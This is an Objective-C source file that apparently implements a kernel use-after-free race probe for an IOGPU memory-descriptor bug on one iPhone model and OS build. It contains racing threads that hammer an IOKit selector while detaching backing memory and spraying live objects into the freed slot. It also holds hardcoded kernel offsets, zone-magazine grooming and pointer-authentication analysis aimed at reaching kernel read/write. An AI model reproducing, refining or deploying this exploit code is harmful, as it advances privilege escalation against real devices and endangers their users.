//
//  P017ConfusedDeputy.m — p017v2 (CVE-2026-64788 GMD MD missing-retain race, iPhone13,2 / 23F77 ONLY)
//
//  fix21 ("p017v5-fix21-livehold-splitcpu") — static + code audit of fix20 on 23F77 binaries:
//   1. autda binds vptr to HEAP ADDRESS P itself, not kernel slide:
//        fn4 (0x95c9554..0x95c9560) and IOSurface assign_shared_ptr (0x9857cb8..0x9857cc4) both do:
//          ldr x16, [obj]; mov x17, obj; movk x17, #0xcda1, lsl #48; autda x16, x17
//      => NO copied vptr, kmsg, inpcb, or attacker-data reclaim at P can EVER pass autda — only a
//         real C++ IOGeneralMemoryDescriptor (0xb0, type 0x80 class) constructed AT P passes.
//         kslide cannot forge this signature. fix20's D-thread cross-zone inpcb/kmsg/page-return churn
//         caused the far=0x00200000000000b0 / ...0048 PAC-fail panics and stole magazine slots. C and D removed.
//   2. fix20 pinned A(tag2), B(tag2), C1(tag2), C2(tag2), D(tag2) all to affinity tag 2 -> B starved (B=0 windows).
//      fix21: A on tag 1, B alone on tag 2 (split cluster). Only B touches the GMD magazine on tag 2.
//   3. fix20 B dropped its single reclaimed GMD after a 500-cycle spin and did vm_allocate + memset(0x4000)
//      inside create_resource before zalloc. fix21 preallocates all backing pages ONCE before race and
//      B allocates an 8-GMD LIVE-HOLD batch immediately after replace (no drop until hold window ends).
//   4. fix20's A "750-cycle spin widens fn4 window" ran in USERSPACE AFTER sel36 returned (widens nothing).
//      Real window is kernel-side inside fn4 between raw load (0x95c9544) and consumer assign_shared_ptr
//      (via 0x985fbb8 -> 0x985fc18 bl 0x9857c88 -> 0x9857cd8), spanning IOSurface creation + ~15 calls.
//      A now runs a tight sel36 loop on tag 1.
//   5. replace_backing_bytes (0x95e20d4) verified: locks SysMemory+0x48 (fn4 takes NO SysMemory lock),
//      allocs NEW GMD at 0x95e2174, releases old MD (vt+0x28) at 0x95e219c, then stores NEW into +0x90 at 0x95e21a4.
//      0x9e65808 in sel36/sel8 thunks is a per-thread TLS slot exchange (not a mutex — refutes "device lock" claim).
//   6. No logging or F_FULLFSYNC in worker threads (fix20 logged+F_FULLFSYNC on replace errors inside B loop!).
//      Monitor thread writes POSIX fd every 200ms with F_FULLFSYNC once/sec. p017_noarm.txt checked mid-race.
//
//  HONEST CEILING: even a clean live-GMD win (consumer calls vt+0x48/vt+0x50 on reclaimed live GMD at P) is
//  user<->user IOMD confused deputy (IOSurface+0x30 <- user GMD). W (write into non-MD kalloc) and S (Shape-1
//  kernel-describing MD occupant) remain closed per notes 05/68 and packs 33–40. Panic != KRW, cd8 != KRW.
//  hasKread stays NO until kread32(kbase)==0xfeedfacf (this probe never sets hasKread).
//
//  Arm-file law: kill switch p017_noarm.txt -> once-latch -> SKU gate -> log open (O_APPEND, no wipe).
//  Race is gated by p017_arm.txt (ARMORY toggle available). Unarmed runs non-racing calib smoke only.
//  ONE tap per force-quit. hasKread=NO always.
//

#import "P017ConfusedDeputy.h"
#import "LabLocalTime.h"
#import "LabDeviceProfile.h"
#import "A14_23F77_LabOffsets.h"
#import <Metal/Metal.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <pthread.h>
#include <mach/mach.h>
#include <mach/thread_policy.h>
#include <mach/thread_switch.h>
#include <mach/vm_map.h>
#include <dlfcn.h>
#include <errno.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdarg.h>
#include <stdatomic.h>

typedef kern_return_t (*p017_iocall_t)(
    mach_port_t, uint32_t,
    const uint64_t *, uint32_t,
    const void *, size_t,
    uint64_t *, uint32_t *,
    void *, size_t *);
typedef uint32_t (*p017_getconn_t)(void *);
typedef int (*p017_detach_t)(void *);
typedef int (*p017_replace_t)(void *, void *, uint64_t);
typedef uint32_t (*p017_gettype_t)(void *);

static p017_iocall_t   p017_iocall = NULL;
static p017_getconn_t  p017_dev_conn_fn = NULL;
static p017_detach_t   p017_detach_fn = NULL;
static p017_replace_t  p017_replace_fn = NULL;
static p017_gettype_t  p017_gettype_fn = NULL;

#define P017_SEL36              A14_23F77_IOGPU_SEL36
#define P017_SEL36_SCIN         A14_23F77_IOGPU_SEL36_SCIN
#define P017_SEL36_SCOUT        A14_23F77_IOGPU_SEL36_SCOUT
#define P017_RES_TYPE           A14_23F77_IOGPU_RES_TYPE_BYTES
#define P017_RES_SIZE           A14_23F77_IOGPU_RES_SIZE
#define P017_SEL36_LEN          A14_23F77_IOGPU_SEL36_LEN
#define P017_MAG_CAP            A14_23F77_ZONE_MAGAZINE_CAP

#define P017_RACE_SEC           30
#define P017_REPORT_MS          200
#define P017_ITER_FLUSH_MASK    0xff
#define P017_AFFINITY_TAG_A     1     /* A holder on tag 1 (own cluster) */
#define P017_AFFINITY_TAG_B     2     /* B freer+reclaim alone on tag 2 */
#define P017_POOL_N             64
#define P017_HOLD_N             8     /* live GMDs held simultaneously across hold window */
#define P017_HOLD_SPIN          40000 /* ~tens of us hold window on P-core, vs 500 in fix20 */
#define P017_BUILD              "p017v5-fix21-livehold-splitcpu"
#ifndef THREAD_AFFINITY_POLICY_COUNT
#define THREAD_AFFINITY_POLICY_COUNT 1
#endif

#define P017_RES_ID_OFF         A14_23F77_IOGPU_RES_ID_OFF
#define P017_RES_DEVW_OFF       A14_23F77_IOGPU_RES_DEVW_OFF
#define P017_DEVW_CONN_OFF      A14_23F77_IOGPU_DEVW_CONN_OFF

static int p017_fd = -1;
static pthread_mutex_t p017_log_mu = PTHREAD_MUTEX_INITIALIZER;
static volatile int p017_stop = 0;
static volatile int p017_race_start = 0;

static id<MTLDevice> p017_mtl_device = nil;
static mach_port_t p017_device_conn = 0;

static id<MTLBuffer> p017_persistent_buf = nil;
static void *p017_persistent_ref = NULL;
static uint32_t p017_res_id = 0;
static void *p017_repl_page = NULL;

static void *p017_pool_pages[P017_POOL_N];
static int p017_pool_n = 0;

static volatile long p017_a_iters = 0;   /* A sel36 kr==0 count */
static volatile long p017_b_iters = 0;   /* B completed hold cycles */
static volatile int p017_a_errs = 0;     /* A sel36 kr!=0 count */
static volatile int p017_b_errs = 0;     /* B detach/replace errors (no file I/O in B) */
static volatile uint32_t p017_last_krA = 0;
static volatile uint32_t p017_last_krB = 0;

static void p017_log_raw(const char *line, BOOL fullSync) {
    pthread_mutex_lock(&p017_log_mu);
    if (p017_fd >= 0 && line) {
        size_t n = strlen(line);
        const char *p = line;
        while (n > 0) {
            ssize_t w = write(p017_fd, p, n);
            if (w <= 0) break;
            p += w; n -= (size_t)w;
        }
        if (fullSync) (void)fcntl(p017_fd, F_FULLFSYNC);
    }
    pthread_mutex_unlock(&p017_log_mu);
}

static void p017_log(NSString *fmt, ...) {
    if (p017_fd < 0) return;
    va_list ap; va_start(ap, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    p017_log_raw([[msg stringByAppendingString:@"\n"] UTF8String], YES);
}

static void p017_set_thread_policy_tag(int tag) {
    thread_affinity_policy_data_t aff_policy;
    aff_policy.affinity_tag = tag;
    (void)thread_policy_set(mach_thread_self(), THREAD_AFFINITY_POLICY,
                            (thread_policy_t)&aff_policy, THREAD_AFFINITY_POLICY_COUNT);
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INTERACTIVE, 0);
}

static id p017_unwrap(id obj) {
    for (int i = 0; i < 8; i++) {
        NSString *cn = NSStringFromClass([obj class]);
        if (![cn containsString:@"Capture"] && ![cn containsString:@"Debug"]) break;
        SEL s = NSSelectorFromString(@"baseObject");
        if (![obj respondsToSelector:s]) break;
        id b = ((id (*)(id, SEL))objc_msgSend)(obj, s);
        if (!b || b == obj) break;
        obj = b;
    }
    return obj;
}

static void *p017_strip(void *p) {
    return (void *)((uintptr_t)p & 0x0000007FFFFFFFFFULL);
}

static int p017_is_heap(void *p) {
    uintptr_t x = (uintptr_t)p017_strip(p);
    if (x < 0x100000000ULL) return 0;
    if ((x & 7) != 0) return 0;
    if ((x >> 28) == 0x16) return 0;
    return 1;
}

static void *p017_ivar(id obj, const char *name) {
    if (!obj || !name) return NULL;
    Class cls = object_getClass(obj);
    while (cls) {
        unsigned int n = 0;
        Ivar *ivs = class_copyIvarList(cls, &n);
        void *val = NULL;
        for (unsigned i = 0; i < n; i++) {
            const char *nm = ivar_getName(ivs[i]);
            if (nm && strcmp(nm, name) == 0) {
                val = *(void **)((char *)(__bridge void *)obj + ivar_getOffset(ivs[i]));
                break;
            }
        }
        free(ivs);
        if (val) return val;
        cls = class_getSuperclass(cls);
    }
    return NULL;
}

static void *p017_ref(id buf) {
    buf = p017_unwrap(buf);
    SEL s = NSSelectorFromString(@"resourceRef");
    if (![buf respondsToSelector:s]) return NULL;
    return ((void *(*)(id, SEL))objc_msgSend)(buf, s);
}

static uint32_t p017_res_id_from(void *res) {
    return res ? *(uint32_t *)((uint8_t *)res + P017_RES_ID_OFF) : 0;
}

static uint32_t p017_res_conn_from(void *res) {
    if (!res) return 0;
    void *devw = p017_strip(*(void **)((uint8_t *)res + P017_RES_DEVW_OFF));
    if (!p017_is_heap(devw)) return 0;
    return *(uint32_t *)((uint8_t *)devw + P017_DEVW_CONN_OFF);
}

static int p017_setup_pool(void) {
    if (p017_pool_n == P017_POOL_N) return 0;
    for (int i = p017_pool_n; i < P017_POOL_N; i++) {
        vm_address_t pg = 0;
        if (vm_allocate(mach_task_self(), &pg, P017_RES_SIZE, VM_FLAGS_ANYWHERE) != KERN_SUCCESS || !pg) {
            return -1;
        }
        memset((void *)pg, 0x41, P017_RES_SIZE);
        p017_pool_pages[i] = (void *)pg;
        p017_pool_n++;
    }
    if (!p017_repl_page) {
        vm_address_t pg = 0;
        if (vm_allocate(mach_task_self(), &pg, P017_RES_SIZE, VM_FLAGS_ANYWHERE) != KERN_SUCCESS || !pg) {
            return -1;
        }
        memset((void *)pg, 0x43, P017_RES_SIZE);
        p017_repl_page = (void *)pg;
    }
    return 0;
}

static int p017_setup_metal(void) {
    if (!p017_iocall) {
        void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY);
        p017_iocall = iokit ? (p017_iocall_t)dlsym(iokit, "IOConnectCallMethod") : NULL;
    }
    if (!p017_iocall) {
        p017_log(@"[setup] dlsym IOConnectCallMethod FAILED");
        return -1;
    }
    void *iogpu = dlopen("/System/Library/PrivateFrameworks/IOGPU.framework/IOGPU", RTLD_LAZY);
    if (!iogpu) iogpu = dlopen("/System/Library/Frameworks/IOGPU.framework/IOGPU", RTLD_LAZY);
    if (!iogpu) {
        p017_log(@"[setup] dlopen IOGPU FAILED");
        return -1;
    }
    p017_dev_conn_fn = (p017_getconn_t)dlsym(iogpu, "IOGPUDeviceGetConnect");
    p017_detach_fn   = (p017_detach_t)dlsym(iogpu, "IOGPUResourceDetachBacking");
    p017_replace_fn  = (p017_replace_t)dlsym(iogpu, "IOGPUResourceReplaceBackingWithBytes");
    p017_gettype_fn  = (p017_gettype_t)dlsym(iogpu, "IOGPUResourceGetResourceType");
    if (!p017_dev_conn_fn || !p017_detach_fn || !p017_replace_fn || !p017_gettype_fn) {
        p017_log(@"[setup] IOGPU syms FAILED");
        return -1;
    }
    p017_mtl_device = MTLCreateSystemDefaultDevice();
    if (!p017_mtl_device) {
        p017_log(@"[setup] MTLCreateSystemDefaultDevice FAILED");
        return -1;
    }
    id mtlDev = p017_unwrap(p017_mtl_device);
    void *devRef = p017_strip(p017_ivar(mtlDev, "_deviceRef"));
    uint32_t dconn = (p017_is_heap(devRef) && p017_dev_conn_fn) ? p017_dev_conn_fn(devRef) : 0;
    p017_device_conn = dconn;
    p017_log(@"[setup] Metal ok _deviceRef=%p dconn=%u pool_pages=%d (preallocated, no vm_alloc/memset in race)",
             devRef, (unsigned)dconn, p017_pool_n);
    return 0;
}

// Fast create on a preallocated page: NO vm_allocate, NO memset, NO deallocation of page.
static id<MTLBuffer> p017_create_from_page(void *pg, uint32_t *out_id, int verbose) {
    if (!pg || !p017_mtl_device) return nil;
    id<MTLBuffer> buf = [p017_mtl_device
        newBufferWithBytesNoCopy:pg
        length:P017_RES_SIZE
        options:MTLResourceStorageModeShared
        deallocator:^(void *ptr, NSUInteger n) {
            (void)ptr; (void)n;   /* pool owns pages; pages freed once at end of tap */
        }];
    if (!buf) {
        if (verbose) p017_log(@"[create] newBufferWithBytesNoCopy FAILED");
        return nil;
    }
    if (verbose) {
        void *ref = p017_ref(buf);
        uint32_t typ = (ref && p017_gettype_fn) ? p017_gettype_fn(ref) : 0;
        uint32_t rid = p017_res_id_from(ref);
        uint32_t rconn = p017_res_conn_from(ref);
        p017_log(@"[create] type=0x%x (want 0x%x) id=%u ref=%p rconn=%u", typ, P017_RES_TYPE, rid, ref, rconn);
        if (!ref || typ != P017_RES_TYPE || !rid) return nil;
        if (out_id) *out_id = rid;
    }
    return buf;
}

static kern_return_t p017_sel36(uint32_t id) {
    uint64_t scalars[P017_SEL36_SCIN] = { id, 0, P017_SEL36_LEN };
    uint64_t out = 0;
    uint32_t outCnt = P017_SEL36_SCOUT;
    if (!p017_iocall || !p017_device_conn) return KERN_FAILURE;
    return p017_iocall(p017_device_conn, P017_SEL36,
                       scalars, P017_SEL36_SCIN, NULL, 0, &out, &outCnt, NULL, NULL);
}

// Numeric error codes ONLY — never logs or touches disk from worker threads.
static int p017_detach_replace(void) {
    void *ref = p017_persistent_ref;
    if (!ref && p017_persistent_buf) ref = p017_ref(p017_persistent_buf);
    if (!ref || !p017_detach_fn || !p017_replace_fn || !p017_repl_page) return -1;
    int d = p017_detach_fn(ref);
    int r = p017_replace_fn(ref, p017_repl_page, (uint64_t)P017_RES_SIZE);
    if (d != 0 || r != 0) {
        p017_last_krB = ((uint32_t)d << 16) ^ (uint32_t)r;
        return -2;
    }
    p017_persistent_ref = ref;
    return 0;
}

static void p017_park_until_go(void) {
    while (!p017_race_start && !p017_stop)
        (void)thread_switch(MACH_PORT_NULL, SWITCH_OPTION_DEPRESS, 0);
}

static int p017_spawn(pthread_t *th, void *(*fn)(void *), void *arg) {
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    (void)pthread_attr_set_qos_class_np(&attr, QOS_CLASS_USER_INTERACTIVE, 0);
    int e = pthread_create(th, &attr, fn, arg);
    pthread_attr_destroy(&attr);
    return e;
}

// THREAD A — tag 1: tight sel36 loop (real kernel fn4 window already spans IOSurface setup -> assign_shared_ptr).
static void *p017_thread_a(void *arg) {
    (void)arg;
    p017_set_thread_policy_tag(P017_AFFINITY_TAG_A);
    p017_park_until_go();
    long local_ok = 0;
    int local_err = 0;
    while (!p017_stop) {
        kern_return_t kr = p017_sel36(p017_res_id);
        if (kr == 0) local_ok++;
        else { local_err++; p017_last_krA = (uint32_t)kr; }
        if (((local_ok + local_err) & P017_ITER_FLUSH_MASK) == 0) {
            p017_a_iters += local_ok; p017_a_errs += local_err;
            local_ok = 0; local_err = 0;
        }
    }
    p017_a_iters += local_ok; p017_a_errs += local_err;
    return NULL;
}

// THREAD B — tag 2 alone: pre-position -> detach+replace (zfree P) -> immediate 8-GMD LIVE batch -> hold window -> drop.
static void *p017_thread_b(void *arg) {
    (void)arg;
    p017_set_thread_policy_tag(P017_AFFINITY_TAG_B);
    p017_park_until_go();

    while (!p017_stop) {
        /* 1. Pre-position magazine on this CPU (only thread touching this zone on tag 2). */
        for (int i = 0; i < (int)P017_MAG_CAP - 1; i++) {
            id<MTLBuffer> t = p017_create_from_page(p017_pool_pages[8 + (i % 16)], NULL, 0);
            (void)t;   /* ARC releases t at end of each loop body -> paired create+drop */
        }

        /* 2. Free old P on this CPU via replace (allocs new MD inside SysMemory lock, releases old MD at 0x95e219c). */
        if (p017_detach_replace() != 0) {
            p017_b_errs++;
            continue;
        }
        if (p017_stop) break;

        /* 3. Immediate burst of 8 LIVE GMDs — kept alive together so P cannot be popped & re-freed by spray churn. */
        id<MTLBuffer> held[P017_HOLD_N];
        for (int j = 0; j < P017_HOLD_N; j++) held[j] = nil;
        int made = 0;
        for (int j = 0; j < P017_HOLD_N; j++) {
            int pi = 24 + ((j + (int)(p017_b_iters & 0xf)) % 32);
            held[j] = p017_create_from_page(p017_pool_pages[pi], NULL, 0);
            if (held[j]) made++;
        }

        /* 4. Hold all live GMDs simultaneously for wide window — no file I/O, no alloc/free in window. */
        for (volatile long s = 0; s < P017_HOLD_SPIN; s++) {
            __asm__ __volatile__("" ::: "memory");
            if ((s & 0x3fff) == 0 && p017_stop) break;
        }

        /* 5. Release batch after window closes. */
        for (int j = P017_HOLD_N - 1; j >= 0; j--) held[j] = nil;
        p017_b_iters += 1;
        (void)made;
    }
    return NULL;
}

static int p017_calibrate(void) {
    p017_log(@"=== p017v2 fix21 calib (non-racing smoke) ===");
    if (p017_setup_metal() != 0) { p017_log(@"[calib] Metal setup FAILED"); return -1; }

    p017_set_thread_policy_tag(P017_AFFINITY_TAG_A);
    uint32_t rid = 0;
    p017_persistent_buf = p017_create_from_page(p017_pool_pages[0], &rid, 1);
    p017_res_id = rid;
    if (!p017_persistent_buf || p017_res_id == 0) {
        p017_log(@"[calib] Persistent resource create FAILED");
        return -1;
    }
    p017_persistent_ref = p017_ref(p017_persistent_buf);
    if (!p017_persistent_ref) {
        p017_log(@"[calib] Persistent resourceRef FAILED");
        return -1;
    }
    uint32_t dconn = (uint32_t)p017_device_conn;
    uint32_t rconn = p017_res_conn_from(p017_persistent_ref);
    uint32_t conn = dconn ? dconn : rconn;
    p017_device_conn = conn;
    p017_log(@"[calib] Persistent id=%u type=0x%x conn=%u", p017_res_id, P017_RES_TYPE, conn);
    if (!conn) return -1;

    kern_return_t kr = p017_sel36(p017_res_id);
    if (kr != 0) { p017_log(@"[calib] A sel36 FAILED kr=0x%x", (unsigned)kr); return -1; }
    p017_log(@"[calib] A sel36 SUCCESS");

    if (p017_detach_replace() != 0) {
        p017_log(@"[calib] B detach+replace FAILED kr2=0x%x", (unsigned)p017_last_krB);
        return -1;
    }
    p017_log(@"[calib] B detach+replace SUCCESS");

    id<MTLBuffer> smoke = p017_create_from_page(p017_pool_pages[1], NULL, 0);
    if (!smoke) { p017_log(@"[calib] spray smoke FAILED"); return -1; }
    smoke = nil;
    p017_log(@"[calib] spray smoke ok");

    kr = p017_sel36(p017_res_id);
    if (kr != 0) { p017_log(@"[calib] A sel36-after-replace FAILED kr=0x%x", (unsigned)kr); return -1; }
    p017_log(@"[calib] A sel36-after-replace SUCCESS — non-racing smoke passed");
    return 0;
}

static void p017_cleanup_all(void) {
    p017_persistent_buf = nil;
    p017_persistent_ref = NULL;
    p017_mtl_device = nil;
    for (int i = 0; i < p017_pool_n; i++) {
        if (p017_pool_pages[i]) {
            (void)vm_deallocate(mach_task_self(), (vm_address_t)p017_pool_pages[i], P017_RES_SIZE);
            p017_pool_pages[i] = NULL;
        }
    }
    p017_pool_n = 0;
    if (p017_repl_page) {
        (void)vm_deallocate(mach_task_self(), (vm_address_t)p017_repl_page, P017_RES_SIZE);
        p017_repl_page = NULL;
    }
}

static NSString *p017_race(void) {
    p017_stop = 0;
    p017_race_start = 0;
    p017_a_iters = 0; p017_b_iters = 0; p017_a_errs = 0; p017_b_errs = 0;
    p017_last_krA = 0; p017_last_krB = 0;

    pthread_t ta, tb;
    int ea = p017_spawn(&ta, p017_thread_a, NULL);
    int eb = p017_spawn(&tb, p017_thread_b, NULL);
    p017_log(@"[race] START %ds build=%s A_spawn=%d(tag %d) B_spawn=%d(tag %d) C/D=NONE holdN=%d holdSpin=%d",
             P017_RACE_SEC, P017_BUILD, ea, P017_AFFINITY_TAG_A, eb, P017_AFFINITY_TAG_B,
             P017_HOLD_N, P017_HOLD_SPIN);
    p017_log(@"[race] HONEST BAR: cd8 (0x%llx) / d00 (0x%llx) = live-GMD retain/swap on user IOMD (NOT KRW). "
             "cc8 (0x%llx) / fn4+0xb8 = autda reject (wrong occupant or freed vt).",
             (unsigned long long)A14_23F77_PANIC_RETAIN_BLRAA,
             (unsigned long long)A14_23F77_PANIC_RELEASE_BLRAA,
             (unsigned long long)A14_23F77_PANIC_CC8);
    p017_race_start = 1;

    BOOL killed = NO;
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSString *killP = [docs stringByAppendingPathComponent:@"p017_noarm.txt"];
    int ticks = (P017_RACE_SEC * 1000) / P017_REPORT_MS;
    int secCounter = 0;
    for (int i = 0; i < ticks; i++) {
        usleep(P017_REPORT_MS * 1000);
        if ([NSFileManager.defaultManager fileExistsAtPath:killP]) {
            killed = YES;
            p017_log_raw("p017_noarm.txt seen mid-race — stopping race threads cleanly\n", YES);
            break;
        }
        secCounter++;
        BOOL doSync = (secCounter % 5 == 0);   /* F_FULLFSYNC at most once/sec, monitor thread only */
        char line[256];
        int n = snprintf(line, sizeof(line),
                         "[race] t=%dms A_ok=%ld A_err=%d B_cycles=%ld B_err=%d lastKrA=0x%x lastKrB=0x%x%s\n",
                         (i + 1) * P017_REPORT_MS, p017_a_iters, p017_a_errs, p017_b_iters, p017_b_errs,
                         (unsigned)p017_last_krA, (unsigned)p017_last_krB, killed ? " [KILLED]" : "");
        pthread_mutex_lock(&p017_log_mu);
        if (p017_fd >= 0 && n > 0) {
            (void)write(p017_fd, line, (size_t)n);
            if (doSync) (void)fcntl(p017_fd, F_FULLFSYNC);
        }
        pthread_mutex_unlock(&p017_log_mu);
    }

    p017_stop = 1;
    if (ea == 0) pthread_join(ta, NULL);
    if (eb == 0) pthread_join(tb, NULL);

    NSString *verdict = [NSString stringWithFormat:
        @"[race] %@ A_ok=%ld A_err=%d B_cycles=%ld B_err=%d. SURVIVED window (if panicked, unslid = PC - KernelCache_slide only; classify cc8/fn4 vs cd8/d00). NOT KRW. hasKread=NO",
        killed ? @"STOPPED by p017_noarm.txt:" : @"FINAL", p017_a_iters, p017_a_errs, p017_b_iters, p017_b_errs];
    p017_log(@"%@", verdict);
    return verdict;
}

@implementation P017ConfusedDeputy

+ (NSString *)tap {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSFileManager *fm = NSFileManager.defaultManager;

    if ([fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p017_noarm.txt"]]) {
        return @"p017 KILLED by Documents/p017_noarm.txt (before log open). hasKread=NO";
    }
    static int s_p017_once = 0;
    if (s_p017_once) {
        return @"p017 already ran in this process — force-quit app before re-running (log NOT wiped). hasKread=NO";
    }
    s_p017_once = 1;

    NSString *gate = [LabDeviceProfile stopUnlessA14_23F77:@"p017v2"];
    if (gate) return gate;

    BOOL armRace = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p017_arm.txt"]];

    NSString *path = [docs stringByAppendingPathComponent:@"p017_confused_deputy_log.txt"];
    p017_fd = open([path UTF8String], O_CREAT | O_APPEND | O_WRONLY, 0644);
    if (p017_fd < 0) return @"p017 log open failed. hasKread=NO";

    p017_log(@"=== p017v2 session %@ build=%s armRace=%d ===",
             LabLocalMilitaryNow(), P017_BUILD, (int)armRace);
    p017_log(@"IDENT iPhone13,2/23F77 gate passed. fix21: A tag%d tight sel36, B alone tag%d 8-GMD live-hold burst on preallocated pages; C/D cross-zone churn REMOVED.", P017_AFFINITY_TAG_A, P017_AFFINITY_TAG_B);
    p017_log(@"static note: vptr autda salt = P | 0xcda1<<48 (address-bound; kslide cannot forge); only real GMD constructed at P authenticates.");

    p017_stop = 0; p017_race_start = 0;
    if (p017_setup_pool() != 0 || p017_calibrate() != 0) {
        p017_log(@"=== verdict: CALIB/POOL FAILED — race not run. NOT KRW. hasKread=NO ===");
        p017_cleanup_all();
        close(p017_fd); p017_fd = -1;
        return [NSString stringWithFormat:@"p017v2 %s calib/pool failed. hasKread=NO", P017_BUILD];
    }

    NSString *ret = nil;
    if (!armRace) {
        ret = [NSString stringWithFormat:@"p017v2 %s UNARMED calib smoke PASSED (no race threads run; ARMORY p017_arm.txt enables race). hasKread=NO", P017_BUILD];
        p017_log(@"%@", ret);
    } else {
        ret = p017_race();
    }

    p017_cleanup_all();
    close(p017_fd); p017_fd = -1;
    return ret ?: @"p017 done. hasKread=NO";
}

@end
